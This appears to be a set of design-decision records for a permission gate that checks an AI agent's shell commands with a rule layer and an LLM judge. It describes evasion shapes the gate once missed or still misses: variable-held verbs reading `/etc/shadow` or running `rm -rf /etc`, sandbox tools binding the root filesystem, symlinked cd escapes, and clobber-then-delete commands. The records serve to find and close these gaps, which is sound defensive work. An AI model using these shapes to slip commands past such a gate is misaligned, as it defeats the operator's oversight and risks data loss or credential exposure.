  produced no verdict, stage 2 runs exactly as before (the cross-check is
  the intent pass's point).
- **Consequence (known):** a skipped stage 2 writes no path report, so the
  D13 parser-gap mining line (`judgePaths` / `floorMisses` on the prompt's
  decision-log line) is absent when stage 1 approved — the floor's blind
  spots for approve-prone shapes are only mineable on the deny/defer side.
- The rest of the D16 machinery stands: `logJudgeDiff` is a no-op on a
  skipped stage 2 (the same no-pair shape as a failed one); the judge
  LEDGER still gets no paths line on floor stops (nothing ran through the
  floor); `recordDspaStop("gate", model)` uses the carried verdict's model.

Suite 3828.

### D23. An opaque argv0 never silences the operand model (2026-10-16)

A live command (`…/srt-bwrap --dev-bind / / bwrap --dev-bind / / …` — the
Steam launch probe, decision-log L94) auto-allowed while a near-identical
manual probe of the same sandbox tool stopped (L26). The audit premise was
"variable blindness"; a probe disproved it. Neither form minted anything:
`firejail --dev-bind / / echo OK` and `/usr/bin/bwrap --dev-bind / /` both
return `paths=[]`, because operand minting is gated on the closed
**path-aware verb set** (`config/bash-patterns.ts:91`, 80 entries) and no
sandbox/mount tool is on it. L26 stopped only because it was wrapped in
`timeout` (a path-aware verb) — the difference between the two ledger lines
was a wrapper, not the path shape.

Two separate gaps follow, and they were deliberately split:

- **Gap A (fixed here): the argv0 is opaque.** `C=cat; $C /etc/shadow` — the
  verb is a runtime value, so the verb-keyed model never engages and the
  operands go uncounted. `pathAwareCommands` membership was read as "no known
  verb → no operand minting", which is the wrong default when the identity is
  unknown rather than merely unlisted.
- **Gap B (deferred, option C′): sandbox tools are off the closed set**,
  `bwrap`/`firejail`/`srt-bwrap`/`unshare`/`mount` included. That is a policy
  addition (operand minting + dangerous-flag stops for a tool family) with its
  own false-positive cost, not part of this rule.

**The rule** (parse layer, `analysis/bash-parser.ts`):

1. **A provable argv0 gets its program's model.** `provableArgv0Name` binds
   the variable when the command text *proves* the value: assigned exactly
   once in the scope visible to that segment (same pre-fork visibility
   var-resolution uses — a `( )` subshell sees only assignments made before
   the fork), and the value is literal — no `$`, backtick, brace, glob, or
   escape, quote pair stripped. `C=cat; $C /etc/shadow` then mints
   `/etc/shadow` like the typed form; the variable form reaches the typed
   form's verdict.

   **Amended 2026-11-28 (4.5.0).** The two "same visibility" walks became one
   call: `provableArgv0Name` asks
   `visibleAssignments(segments, segIdx, assignments).get(name)` — D7's
   scope-chain visibility — and is provable only when that yields EXACTLY ONE
   value (`bash-parser.ts`). `provableArgv0Name` itself stays local to
   `analysis/bash-parser.ts`: one helper, one file; the shared authority is the
   visibility, not a location the argv0 rule grows.
2. **Word splitting is bash's, so it is modelled.** An unquoted `$C` splits:
   `C="rm -rf /etc"; $C` hands the shell `[rm, -rf, /etc]` — the value's
   remaining words become synthetic arguments carrying the argv0 node. A
   quoted `"$C"` is one argv: the whole trimmed value is the name (a value
   with spaces in it is no verb on the closed set → rule 3).
3. **Unknown program name ⇒ worst-case operands.** An unprovable argv0
   (unset, ambiguous — more than one candidate value, as a branch-arm write
   leaves it — `C=$(…)`, glued `$DIR/bin`, `${C:-cat}`) or a
   provable one off the closed set: the verb-keyed flag/path classes do not
   exist, so **every non-flag operand is a candidate file operand** — worst
   case, not best, and the opposite of the old silence. (4.4.0 also listed
   "reassigned twice" here; since 4.5.0 two literal writes before the segment
   are one value — the last wins — so `C=head; C=tail; $C f` is provable as
   `tail`. What refuses is ambiguity, not repetition.)
4. **A literal verb off the closed set keeps that set's blind spot** —
   deliberate asymmetry. The closed set is a false-positive budget for
   *known* verbs (`ls`, `cat` and friends, where minting every argument would
   be noise). A variable-held verb states no identity at all, which is exactly
   how a verb-keyed rule gets dodged, so it gets no benefit of the doubt.
   Closing gap B means adding verbs to the set, not widening rule 4.
5. **The obscured position is a flag, not a location.** The token goes to the
   parse result's `obscuredArgv0` (per-token dedup), surfaced on
   `CommandAnalysis` and folded into `safety.hasUnsafePattern` (packet
   `obfuscation:`), which also keeps it out of `canBeAutoAllowed`. No
   `<unresolved-var>`-style sentinel: the argv0 is a shell token, not a
   filesystem location, and a marker would invent one for a program name —
   the docs' own warning about opaque refs.

**Accepted overlap.** The older text-level check (`OBfus_VAR_HOLDING_CMD_RE`,
`analysis/obfuscation.ts:6`) still flags any `$VAR`-led segment, so a
*provable* verb stays labeled unsafe even though the parse is quiet — two
sources for one signal. The parse is the accurate one; retiring the regex is
a follow-up (evaluators and case rows read the techniques list today).

**Still open after this rule:** variable-held *flags* under a literal verb
that is off the closed set (rule 4's shape with `$V` arguments), and gap B.

### D24. A `cd` target held by a literal assignment resolves (2026-11-10 spec, shipped 4.4.0)

**Evidence.** Session `2026-11-10T05-39-13-167Z_01a1c3f7…` (OCR work), 220
bash calls through `tools/replay.mts` floor-only with the session's grants
modelled (`--read-dir <corpus> --read-dir /tmp/ocr-ab --write-dir /tmp/ocr-ab`):
70 auto-allow / 150 prompt. 15 stops read `runtime working directory
unresolvable (cd target not statically knowable)`, and every one is the shape
`C="<literal path>" ; cd "$C" || exit 1 …`. Two spellings of one directory, one
grant set, a synthetic session each: `C=/tmp/cdtest; cd "$C" || exit 1; rg foo
V1.txt` → PROMPT (that stop) against `cd /tmp/cdtest; rg foo V1.txt` →
AUTO-ALLOW. The operands are not the problem — `C="…/corpus"; cat "$C/V1.txt"`
resolves through `analysis/var-resolution.ts` in the same shape. Only the cwd
thread refuses to read the table: `analysis/cwd-tracking.ts` bails at the
expansion guard (``if (/[?*[\]$`]/.test(homeTarget)) return { kind: "unknown" }``,
~168) and nothing before it consults `analysis.assignments`, even though
`trackEffectiveCwd`/`cdBaseBounds` already receive it (for `homeReassigned` and
the loop-cd in-list).

**Why this is the worst stop class in the floor — three failures at once.**

- **Unjudgeable.** Only a miss stop may be intent-cleared
  (`gate/fallthrough.ts:462-466`), and this one DOES carry a miss
  (`gate/dspa-gate.ts:1256`, `withMisses([unresolvedFact(token, p)])` with
  `token === null` for a cwd marker), so intent engages and can only come back
  empty: `resolveUnresolvedPaths()` asks about the command's real `pd.unresolved`
  tokens and `<unresolved-cwd>` is not one of them, so the answer map is always
  empty → the guard faults `unanchored location unanswerable (<unresolved-cwd>)`
  (`gate/dspa-gate.ts:821`); a floor-only replay of the synthetic case shows it
  as `guard: "no verdict"` with the miss carried
  (`token: "<unresolved-cwd>", prefix: ""`). Its anchor is
  `""` because the marker is not absolute
  (`staticPrefixOf("<unresolved-cwd>/V1.txt") === ""`).
- **Ungrantable.** The marker names no directory, so the prompt has nothing to
  offer as "Always (paths)" and no dir grant can ever cover it.
- **Misleading.** `cdBaseBounds` returns `unbounded: true` and the packet's base
  line reports the session cwd — for these 15 commands both the judge and the
  user read a base the command never ran in.

`docs/dspa-intent-floor.md:53` still states this stop "carries none [no miss],
so it never reaches intent". It carries one; the table's practical outcome is
unchanged because the miss is unanswerable.

**The rule.** In `analysis/cwd-tracking.ts`'s `resolveCdTarget`: fold the target
when the token is exactly `$NAME` / `${NAME}` and the command's own text proves
the value, then hand the folded string to the **existing** literal pipeline
(`expandHomeToken` → expansion guard → `expandTilde` → `path.resolve` →
`fs.statSync().isDirectory()` → `thread` / `unchanged`). "Proves" = the
`provableArgv0Name` invariants (D23 rule 1), already written for the same
question in the argv0 position: assigned exactly once among the assignments
visible to the segment (pre-fork bound), value literal
(`NON_LITERAL_VALUE_RE` = ``[$`{}*?[\]\\]``), quote pair stripped, non-empty.
Extract that core as one helper (name + segments + assignments + segIdx →
value | null; the node→text step stays at the argv0 site) so there is ONE
definition, as D23 demanded of the fetch-form scan.

**Closed set, v1 = the bare form only.** Measured here: 14/15 bare, 1
`cd "$C/corpus-patches"`, 0 `${NAME:-literal}`. Stays `unknown`, exactly as
today: glued `$C/sub`, `${NAME:-default}`, loop-bound names (`seg.loopCdInList`
keeps its own path), `cd -`, any value carrying an expansion or glob, any name
assigned twice. A naive substitution that skips the proof step leaves the glued
form unbounded (1/15) and is not the rule.

Signature: `resolveCdTarget(seg, cwd, homeFixed, ctx?)` with
`ctx = { assignments, segments, segIdx }` — both call sites (`cdBaseBounds:222`,
`trackEffectiveCwd:287`) already iterate with an index, so the plumbing is two
lines. `homeFixed` keeps precedence: a reassigned `HOME` still disables static
`$HOME`.

**Why the bound argument survives.** `cdBaseBounds` says the base is the session
cwd or "the target of a LITERAL cd that existed when the gate stat'd it". A
folded target passes the same `statSync`, so it is a literal cd with a proof
step in front — the sentence gains a word, the candidate set gains nothing.
Fail-closed is inherited unchanged: nothing re-narrows after an unresolvable cd,
so a fold that misfires leaves the old `unknown`/`unbounded` verdict standing
for the rest of the command.

**Second site, one lookup.** `unresolvedFact` (`gate/dspa-gate.ts:1197-1214`)
anchors a miss with `staticPrefixOf(t)` on raw text. `$C/V$v.txt` is not
absolute, so the anchor is `""` even though `C` is a literal assignment in the
same command — and an unanchored miss is answered ONLY by the path resolver
(§4.2), so each such token (16 in this session) burns a resolver call and can
never be covered by a dir grant. Fold the leading `$NAME` with the same helper
before cutting and take `prefix` from the folded string: the miss is anchored,
reports the real prefix, is grantable by "Always (paths)", and skips the
resolver round-trip. `$v` stays dynamic — the miss stays a miss, only nameable
now. Deliberate difference from the cd rule: this site has no segment index for
the token, so it demands the name assigned exactly once in the WHOLE command
(stricter than visibility). `miss.token` is untouched — it is the resolver's key
and the ledger's dedup key.

**Accepted tightening.** Anchoring changes how the guard filters an answer
(`anchorAnswer`, `gate/dspa-gate.ts:757-758` requires a reported path under
`miss.prefix`) — sound, because the prefix comes from the command's own text,
but it is a behavior change for tokens that prompt today, so the tests cover the
anchor and not only the fold.

**Counterfactual.** Same 15 commands, same grants, fold only the cd target: 15
hard stops → 0, 8 gate-ok (judgeable). No command becomes an auto-allow from the
fold alone; what changes is that "unjudgeable and ungrantable" becomes "ordinary
gate path".

**Tests** (`test/cwd-threading.test.ts`): parity — the folded verdict equals the
typed-literal verdict; refuse — assigned twice, assigned after the cd, assigned
only inside a `( )` that died, value with `$`/glob/empty, `cd -`, loop-cd, glued
tail; the `HOME`-reassigned interlock; `cdBaseBounds` for a folded cd (bounded,
candidates = {session cwd, folded target}); anchor — `$C/V$v.txt` → prefix is
`C`'s directory while `$v` stays dynamic.

**Shipped (4.4.0, `fix(analysis)`).** The fold landed with three deliberate differences from the
spec above, and one part of it still open.

- **Not the bare form only.** The whole raw target goes through
  `substitute`, so `cd "$C/corpus-patches"` (1/15 in the evidence session)
  and `cd $C/..` resolve too — the substitution is sound wherever the value
  is provable, and restricting it to `$C` alone would leave the glued half of
  the corpus on the marker.
- **A glob value is refused, not folded.** `strictLiteral`
  (`analysis/var-resolution.ts`) rejects `* ? [ ]`, `$( )` and backticks in
  the raw or the resolved text. For a cd the reason is stronger than "the
  value carries an expansion": `cd /etc/*` is a CANDIDATE SET — bash may take
  two arguments and FAIL, leaving the cwd where it was, so the first directory
  the glob matches is not the runtime cwd. `SubResult.globCollapsed` exists
  only to let that check see a value that came from a collapsed glob; the
  path-token side is unchanged (a glob base dir is still sound for reads).
- **A write AFTER the cd is accepted.** The spec listed "assigned after the
  cd" as a refuse row; the records are position-ordered (`Assignment.at`), so
  a later write cannot have changed an earlier cd. What must be refused is a
  write the records CANNOT SEE, and that is undetectable from records alone:
  the parser records statement-position depth-0 assignments only, so a
  subshell-local `( V=x )` produces no record at all, and an "assigned exactly
  once" invariant would pass it. The guard is therefore the text count —
  `records(NAME) < occurrences of NAME= in the command text → unknown` — which
  also catches if/then-arm and loop-body writes, plus `dynamicallyWritten`
  for the non-`=` writers (`+=`, `++`, `(( ))`, `for V in`, `read V`, `eval`,
  `printf -v`). An env-prefix `V=x cmd` counts in the text and not in the
  records: it costs one refusal for a rarer shape.
- **Plumbing.** `resolveCdTarget(seg, cwd, homeFixed, statics?)` where
  `statics = { segments, idx, assignments?, commandText }`;
  `cdBaseBounds`/`trackEffectiveCwd` take a trailing `commandText`, and the
  four call sites (three in `analysis/command-analysis.ts`, one in
  `gate/dspa-gate.ts`) pass it. NO COMMAND TEXT, NO BINDING — a caller that
  withholds the text gets today's `unknown`.
- **The counterfactual above is confounded (measured on 4.4.0).** Every one
  of the 15 evidence commands is a `cd "$C" || exit 1` spelling, and the
  `||` is a second, independent cause of the marker: with the fold in,
  `C=/abs; cd "$C" || exit 1; rg foo V1.txt` still ends with
  `effectiveCwds = [cwd, null, null]` and `V1.txt` marked — and so does the
  fully literal `cd /abs || exit 1; rg foo V1.txt`, which no fold can touch.
  What the fold frees is the chain-free spelling (`cd "$C"`, `cd "$C/sub"`,
  `cd "$C" && …`). The defensive idiom needs its own rule, and a sound one is
  available: when the `||` side TERMINATES the shell (`exit`, `return`), the
  later segments of that shell run only if the cd succeeded, so its base is
  definite — D7's ambiguity is about a right side that goes on running
  (`|| echo`, `|| true`: measured still unbounded, correctly).
- **Still open.** The second site — anchoring `unresolvedFact`'s miss with a
  folded leading `$NAME` so it becomes grantable and skips a resolver round —
  is NOT implemented.
- **4.5.0 replaced the text-count guard with recorded scopes.** The guard above
  (`records(NAME) < occurrences of NAME= → unknown`) existed because the
  parser recorded depth-0 statement assignments only, so an invisible write was
  undetectable from records. Assignments are now recorded at every depth with
  their `scope` chain, which is the same fact the path-token resolver needed
  (D7 amendment) — so the regex is deleted from `cdLiteralTarget`, and
  `provableArgv0Name` asks the same `visibleAssignments` for its own visibility
  (D23 rule 1 amendment).

### D25. A `cd` through a symlink re-bases to the real directory (2026-11-22)

**The hole.** With `link → /elsewhere`, `cd ./link && cat ./passwd` opened a
file OUTSIDE the session cwd while the analysis named it UNDER it:
`resolveCdTarget` threaded `path.resolve(base, target)`, so the effective base
kept the link's spelling and every location built under it (`<cwd>/link/passwd`)
read as inside to the read bar, the outside set and the prompt's `outside …`
line. Measured against the pre-3.56 tree: `paths: ["<cwd>/link/passwd"],
outside: []` for a file the gate had no claim on.

**The rule.** One place decides what a cd target IS: `resolveCdTarget` stats the
target and, when the disk answers, threads the **realpath** (`fs.realpathSync`),
so base, locations and bars name the directory the shell actually entered —
`resolvePathReal` already did this for every *word* ("a symlink-escaping word
names its REAL target", D15), the cd base was the one place it did not.
A target the disk cannot answer (it does not exist) keeps today's answer: the cd
cannot succeed, the base does not move, and the reads stay under it — covered by
its own test row so the widening cannot become a guess.

**Same identity, three more places.** The rule is the same fact, asked where a
location is compared or remembered:
- `getOutsideCwdPaths` canonicalizes the session cwd before containing
  (`realCwd`), so a cwd the harness spelled as a link (`~/work/proj` →
  `/data/proj`) no longer stops on every read inside it. The lexical spelling is
  still tested, so the change only ever WIDENS the bar: nothing that was inside
  before becomes an unexplainable stop.
- `withReal` (`config/path-rules.ts`) adds each bar directory's realpath spelling
  to the list once, which is where the hand-listed `/private/tmp` and
  `tmpdirReal` entries came from; the operator's `halter.readDirs` get the same
  treatment.
- the path resolver's cache key gains `pd.cwd` (`judge/path-resolver.ts`): the
  tokens resolve against the base, so a map computed in one directory was
  answering in the next.

**Why the bound argument still holds.** `cdBaseBounds` says the base is the
session cwd or "the target of a LITERAL cd that existed when the gate stat'd
it" (D24). A symlinked target passes that same `statSync`, so the candidate set
is unchanged; the only difference is that the candidate is named by its real
spelling, which is the spelling every location arrives in.

**Tests** (`test/cwd-threading.test.ts`, `test/path-analysis.test.ts`): relative
and absolute cd through a link — the base is the target, the location is the
real path, and `getOutsideCwdPaths` reports it outside the cwd (both rows fail
on the pre-3.56 tree); a cd that cannot succeed keeps the base and the read
stays inside; a symlinked session cwd holds its real children inside while the
target's sibling and `/etc/hosts` still stop.

### D26. The bytes a copy moves are read for the judge (2026-11-22)

**The hole.** A file write carries its new content to the judge; a copy does
the same thing to a file that already exists, and the packet said nothing about
it. Measured on `.log/decisions.jsonl` (the 515-decision corpus live on
2026-11-22): **13 copy/move/tee-class bash commands reached the judge — 10
approved, 2 deferred, 1 arrived with no verdict**; the whole log holds 5
defers, so this shape supplied two of them. The deferrals named the cause
themselves: "missing information". Under the judge's own rule — approve only
what is fully verifiable — an invisible payload is not a judgment in either
direction, and a 10-approve rate on unseen bytes is the same prompt-engineering
failure D11 fixed for trimmed script content, in a smaller window.

**The rule is semantic, not a verb list.** Content is shown when a command
makes an existing local file's bytes appear at another path: `cp`, `mv`,
`install`, `split` (the write-role table's WRITE_LAST family minus `ln`, which
creates a name and moves nothing), plus `dd if=A of=B` and `cat A > B` / `cat <
A > B`, where the destination is a flag value or the shell's redirect rather
than an operand. Not shown, for a stated reason in each case: `tee` (its
payload is already in the command text, which the packet carries in full),
`sed -i` and `patch` (the bytes are COMPUTED, not relocated — that content is
D11's job for writes, and there is no source file to read here), links and
`mkdir` (no bytes).

**Whole or not at all.** A shown file rides entire, same as D11's script and
write payloads: half a file is the same failure with more confidence. The
packet section carries no caps of its own; the limits are the read's.

**Limits, because this read happens while the operator waits.** 1 MB per file
(`MAX_MOVED_FILE_BYTES`, the line `handlers/file.ts` already uses for its
pre-read), 8 files per command (`MAX_MOVED_FILES`); beyond that the files are
named, with the ones past the count tallied as a number. A command that moves
more than this is bulk, and bulk is the floor's business, not the packet's.

**What is never read, and says so.** A source the credential scan matches —
the packet names the path and the matched rule, never the bytes: the judge
cannot stop the copy either way (a credential stop is advisory and its packet
still goes), so reading would only place a secret in front of a model. Nothing
under `/proc`, `/sys`, `/dev` (a read there can hang or balloon). Binaries.
Folders and archives — `cp -r dir dest`, `tar x`, `unzip`: named with their
file count, contents not read; walking a tree reads far more material than the
command's name suggests, and the payload is not one file's bytes. A source the
analysis cannot place (`$VAR`, a brace the tokenizer flags, a segment after an
unresolvable `cd`): named as unresolvable — guessing the session cwd would
present some other file's bytes as this copy's payload, which is worse than
saying nothing.

**Globs expand.** `cp *.test.ts test/` is a statement about every match, so
halter lists them (`fs.globSync` — the house glob, the same one the credential
scan and the parser use, against the segment's effective base) and shows each
match's content. A glob that matches nothing, and one that cannot be listed,
are named as such. This is the only widening of what the analysis claimed: the
rest of the packet reports what the parser resolved, and here the shell's own
expansion is reproduced rather than skipped.

**Both passes.** One read, one `moved` field on the bash input, so stage 1 and
the stage-2 retry see the same bytes — the two passes disagreeing about the
payload would be a bug dressed as a second opinion.

**The destination, where the shell's rule is certain.** `cp A B` lands at `B`;
`cp A… DIR/` (or `-t DIR`) lands at `DIR/<basename>`; that is the whole rule, so
the packet states it and adds whether the destination already holds a file.
Otherwise — `split` names its outputs by prefix, an operand the analysis
cannot resolve — the line says the destination is not resolvable and the
new/overwrite fact is dropped. The OLD content of an overwritten file stays
out: a file write's packet does not show what it replaces either, and the fact
that it does replace something is in the line.

**Named non-goal.** `dd` has no write-role entry, so `dd if=A of=B` still
mints no write operand for the write bar (`analysis/write-roles.ts`) — a
pre-existing gap, unrelated to content and needing its own table decision. This
change reads the payload; it does not fix the bar's blind spot.

**Tests** (`test/moved-content.test.ts`, 31 rows): the verbs and the
redirect/`dd` forms; `-t` versus a trailing operand; a wrapper (`timeout 60 cp
…`) is still the same copy; a pipeline that copies and moves; glob expansion
with its no-match row; every named-instead-of-read row (credential source
naming its rule, `/proc`, over-limit, binary, folder with its count,
unresolvable source, unknown run directory, absent source); the 8-shown-plus-one
omitted row; and eight commands that move no bytes getting no read at all.
`test/judge.test.ts` pins the section's rendering (heading, the fact line with
size and new/overwrite, the named-instead-of-read lines, the omission tally, the
grown fence); one `test/judge-prompt.test.ts` row runs the chain end to end —
real `cp`, real files, packet as the model receives it.

### D27. The rm carve-out exempts only bytes the command created (2026-11-22)

**The contract (D8, unchanged).** A command that creates a file outside the base
and rms it in a LATER segment is a self-cleaning dev loop: judgeable, not a
floor stop. The exemption's whole premise is that the deleted bytes are the
command's own. Two shapes claimed the exemption without earning it.

- **A read cannot sign a deletion.** `cat < "$OUT/important.txt" && rm
  "$OUT/important.txt"` was judgeable with `important.txt` living outside the
  bar before and after the command. The self-write collector matched the redirect
  operator without asking its direction, so an INPUT redirect — a read —
  registered as a creation. Output redirects only (`IN_REDIRECT_RE` dropped from
  `checkRmTargets`). Measured: judgeable before, stop after.
- **Overwrite is not creation.** `echo x > "$OUT/existing.txt" && rm
  "$OUT/existing.txt"` was judgeable with `existing.txt` on disk at analysis
  time. The first segment destroys pre-existing bytes outside the bar and the
  second removes the evidence; that is exactly what the carve-out exists to leave
  at the floor. `recordSelfWrite` still records the write, but the exemption now
  needs the path inside the base **or absent at analysis time**. Measured:
  judgeable before, stop after.
- **What the fix keeps.** `echo x > "$OUT/brand-new.tmp" && rm
  "$OUT/brand-new.tmp"` — the shape D16 mined out of the dev loop — stays
  judgeable, measured on both trees. The ordering rule is untouched: create THEN
  delete (`rm f && echo x > f` still gets no exemption), and a non-concrete
  target (glob, variable, computed) was and stays ineligible for the exemption.
- **`--` ends the flags.** `rm -- -rf` stopped with `rm without explicit
  targets`: the terminator was swallowed as a flag and everything after it too,
  so a command with real targets claimed to have none (a false stop) while a
  filename named `-rf` was read as `-r`. Now judgeable, measured. Flag scanning
  stops at the first bare `--`; a lone `-` is still the stdin target it was.
- **The segment's cwd is the base, not the session's.** Targets resolve against
  `analysis.effectiveCwds` (the D24/D25 lineage) instead of `pd.cwd`. Same
  verdict, honest reason: `cd <outside> && rm f.txt` stops either way, but the
  line was `touches paths outside base (<dir>)` — the base flag, which tells the
  judge nothing — and is now `rm target outside base (f.txt)`. A relative target
  under an UNRESOLVABLE segment cwd fails closed inside `checkRmTargets` as well;
  every shape tried that could reach that branch already stopped upstream at
  `delete target location unprovable`, so it is defence in depth, not a new stop.
- **Named limit.** "Absent at analysis time" is an `fs.existsSync` in the gate —
  the same analysis-time race the delete-scale glob count already accepts. A file
  some other process creates between that stat and the `rm` is not what this
  exemption is about, and nothing here claims to see it.

**Tests** (`test/review-security-fixes.test.ts`, 5 rows; 3 fail on the
pre-amendment tree): the input-redirect read, the pre-existing clobber, the
brand-new scratch that must still pass, the effective-cwd delete of the
just-left directory, and `rm --`.

### D28. An advisory stop pays a judge call only where a verdict adds something (2026-11-27)

> **Superseded by D36 (2026-11-29).** The measurement below held for the
> classes where a verdict only restates the stop; it did not hold for the ones
> whose reason states a PARSE failure and leaves the location unknown.
> `ADVISORY_JUDGED_STOPS` no longer exists — every advisory stop pays the
> call. Read the rest as the history of a two-day decision.

**What this amends.** D16's "everything reaches the judge" and D22's
"**Stage 1 always runs on a floor stop**" are now scoped, not repealed: an
advisory stop still always *stands* (never an auto-allow) and a verdict is
still always advice — but the blocking pre-prompt call is paid only on
`ADVISORY_JUDGED_STOPS` (`network-egress`, `absolute-bar`, `dangerous`,
`credential-pattern`, `untrusted-package`), and D22's stage-2 skip no longer
applies to `untrusted-package` (`CONTEXT_ALWAYS_STOPS`). Both sets are
exported and pinned by test. The six pure-scope stops (`outside-base`,
`delete-scale`, `full-fs-scan`, `unverifiable-glob`, `unvetted-option`,
`tool-consent`) prompt bare, with `judgeSkipped: "not-run"`.

**Why — measured, 96 floor stops on this machine's ledger.** The verdict on
the scope classes was information the operator did not act on:
`delete-scale` 6 approve / 0 deny (6 allowed), `network-egress` 4/4 (4
allowed), `outside-base` 27 approve · 5 defer · 1 deny · 3 no-verdict (all 36
allowed, 10 via `Allow dir`), `full-fs-scan` 2/2 approve (1 allowed, 1
denied — the one counterexample here). The classes where the judge's denial
did carry weight (`credential-pattern`: 1 deny, operator denied;
`judge-declined`) kept their call. A pure-scope stop already names its exact
locations in its own reason (`outside base (session …)`, `full filesystem
scan (… /)`), so a stateless verdict on it restates the stop for ~0.6k
fixed tokens and the latency of a local call.

**This is deliberately not a repeat of `e315cc8`** (D22: making floor stops
bare went "past the spec" and was reverted the same day, 2026-10-03).
The differences, all three of them: (a) it is decided and recorded here, with
the set exported and pinned by a test — the drift D22 complains about is now
a failing row, not a silent behaviour; (b) `Explain` is offered on every bare
stop, so the call is one click away instead of absent; (c) the stop that made
D16's incident painful — the rm/danger class — kept both stages.

**The trust stop gets MORE context, not less.** `untrusted-package` is not a
scope question: the floor names a *name*, and "what is this package, does it
belong in this project" is answered by the session context that only stage 2
carries. Stage 1 is stateless — it knows names, not this repo — so its
`approve` was precisely the case in which D22 suppressed the informed pass
(ledger: `npx vitest` in a repo whose test runner is vitest, approved 4/5 by
stage 1 and allowed anyway). On this stop both stages always run, so the
verdict in the prompt is the contextual one. Cost: two sequential calls on a
rare stop (5 in the whole log). Benign-name recognition itself stays
deterministic and token-free where it belongs: `TRUSTED_PACKAGES`
(`config/trusted-scripts.ts`) for `uv run --with`, and
`halter.trustedPackages` plus the prompt's `Trust:` row for the npx/uvx fetch
forms — the judge is asked about *fit*, never about *whether to trust*.

**Tests** (`test/dspa.test.ts`): membership of both sets pinned directly, and
`npx <untrusted>` with a stage-1 approve reaching stage 2 (red without the
`CONTEXT_ALWAYS_STOPS` exemption — "expected to be called 1 times, but got 0
times"). Suite 4808.

**Amended 2026-11-28 (4.6.0) — `outside-base` is judged again; the rest stay
bare.** The operator asked for the verdict back on this class after a scratch
teardown (`rm -rf <dir>` outside base) stopped with `judgeSkipped: "not-run"`
and rendered only generic flag text — `recursive delete`, `forced delete`, `file
modification` — which describes the OPERATION, not the target. The question at a
`rm` outside the base is "which directory is this, and is it what I think it
is", and that is exactly the answer a stateless stage-1 pass gives and the
floor's reason never can. Two things did NOT change: the stop still stands (a
verdict on a scope stop is advice on the prompt, never an auto-allow — V-h
keeps a bar keyed on blast radius or location the operator's call), and D22's
stage-2 skip still applies on an approve, so this is ONE extra call per
outside-base prompt. The 2026-11-27 measurement is not overturned — 27 approve
/ 36 says the verdict rarely changes the outcome; it says nothing about whether
the operator reads it, and the bare prompt turned out to leave the operator
without enough to decide. The classes that remain bare (`delete-scale`,
`full-fs-scan`, `unverifiable-glob`, `unvetted-option`, `tool-consent`) state a
SHAPE, not a place; their flags are the whole message.

### D29. A terminating `|| exit` branch proves the left side (2026-11-28)

**What this amends.** The cwd-threading transition "`precedingOp ||` → unknown
BEFORE recording" (analysis/cwd-tracking.ts) keeps its freeze for the branch
segment itself, but no longer propagates it past a branch that is exactly a
shell `exit`: `cd "$C" || exit 1; rg foo f` now analyzes `rg` under `$C` (given
D7/4.5.0 binds `$C`), where before 4.7.0 the base went unknown and every later
relative operand was an unresolved-cwd prompt.

**Why — it is a proof, not a guess.** Reaching any segment after
`cd X || exit <n>` means the shell is still alive, which is only possible when
the left side succeeded; the failure path ends the shell. So the runtime cwd
for those later segments is exactly `X` — the base as tracked before the freeze.
The branch segment keeps the unknown base (it runs only when the cd failed,
where the cwd is wherever the statement left it), and a backgrounded branch
restores nothing (the outer shell continues whatever the subshell does).

**`return` is deliberately excluded**, unlike `exit`. Whether a script is
sourced is not knowable statically, and in the form halter actually gates
(`bash -c "…"`, `bash script.sh`) `return` at top level is an error and bash
CONTINUES with the original cwd: measured
`bash -c 'cd /tmp/does-not-exist || return; echo REACHED $PWD'` →
`REACHED /tmp`, status 0. Treating it as a terminator would under-flag.

**The predicate is shape-conservative** (`isShellExit`): the whole segment must
be the verb plus at most one simple argument (`exit`, `exit 1`, `exit $?`). A
pipe stage (`exit 1 | cat` — exits a subshell, the shell continues), a redirect,
a command substitution, or quoting leaves the freeze in place.

**Measured on this machine's ledger** (`decisions.jsonl`, 1947 rows, 1505 bash,
window 2026-11-24 → 2026-11-28): **no genuine `cd … || exit` command** — the 5
rows the pattern finds are today's own commands *about* the rule (commit-message
heredocs and the `bash -c` probe). So this corpus cannot show a flip either way.
D24 recorded all 15 of its evidence commands as this spelling, but that session
is 2026-11-10 — outside the current log window. The rule exists for the scripted
form going through the gate, where the unresolved-cwd prompt was the whole cost.

**Related, NOT changed:** the mirror `cd X && exit 1; rg f` keeps today's base
`X`, although reaching `rg` there proves the cd FAILED (the real cwd is the
statement's start). That is an existing under-flag in the general `&&` rule
(every `cd X && <may fail>` has it), it needs a {target, prior} base set to fix
properly, and the `&&`-terminator spelling is rarer still. Filed as a queue
candidate rather than folded in here.

**Tests** (`test/cwd-threading.test.ts`): parse-level positive rows (literal
target, `$V` target, `exit`, `exit $?`, a following `rm`), five negatives
(`|| exit 1 | cat`, `|| exit 1 > /dev/null`, `|| exit "$(id)"`, `|| return 1`,
`|| echo nope`), and synthetic-segment rows pinning the branch segment's own
unknown base and the backgrounded case. Suite 4834.

### D30. Where a verdict speaks, the flag list stops repeating it (2026-11-28)

**The premise first, because it was asked:** the prompt has always shown the
judge's brief explanation when a verdict exists — `judgeVerdictBlock`
(`judge/verdict.ts`) renders `verdict.explanation` as the block's FIRST line,
then `→ APPROVE (low, s1)`, and /dspa and /dspat call the same renderer. What
rendered no explanation was a stop with **no verdict at all** (the D28 bare set,
`judgeSkipped: not-run`) — which is the thing 4.6.0 changed for `outside-base`.
That also settles the queued "drop `explanation` from stage 1's required output"
idea: the field is not spare output, it IS the prompt's reason line. Retired.

**What changes.** When a /dspa prompt carries a verdict, the bash body's
shape-only risk lines drop out (`ui/prompt-builder.ts`, `KEEP_UNDER_VERDICT`,
through `underVerdict` — the flow passes `!!dspa?.verdict`). Kept: the delete
family (`rm (any file deletion)`, `recursive delete (-r/-R)`,
`rmdir/unlink/mv/cp (file modification)`), `full filesystem scan (…)`, and
`git location outside the working set (…)` — blast radius and location, the
two things a sentence about the command cannot carry. Dropped, measured against
this machine's 117 logged prompts (38 distinct strings): `pipe operator` 32,
`shell output redirection` 36, `python (script execution)` 38, `input
redirection`, the archive/heredoc/timeout forms, `curl/wget`, `rsync`, `ln`,
`patch/install`. A stop with no verdict renders its flags exactly as before —
for those, the flags are the message (D28).

**Why.** The operator's reference point was Gemini CLI's box: *flagged unsafe /
the command / short reason / allow, not allow*. Halter's was title + up to six
`·` lines + four choices, and 4.6.0 made it two lines LONGER by adding the prose
— correct information, in a box that had already said it in tags. `python
(script execution)`, the single most frequent line, is what the prose is about,
not news.

**What does not move.** The tier-2 "Always" confirmation keeps the full flag set
(it is the standing-grant warning, where the prose is absent); the decision log
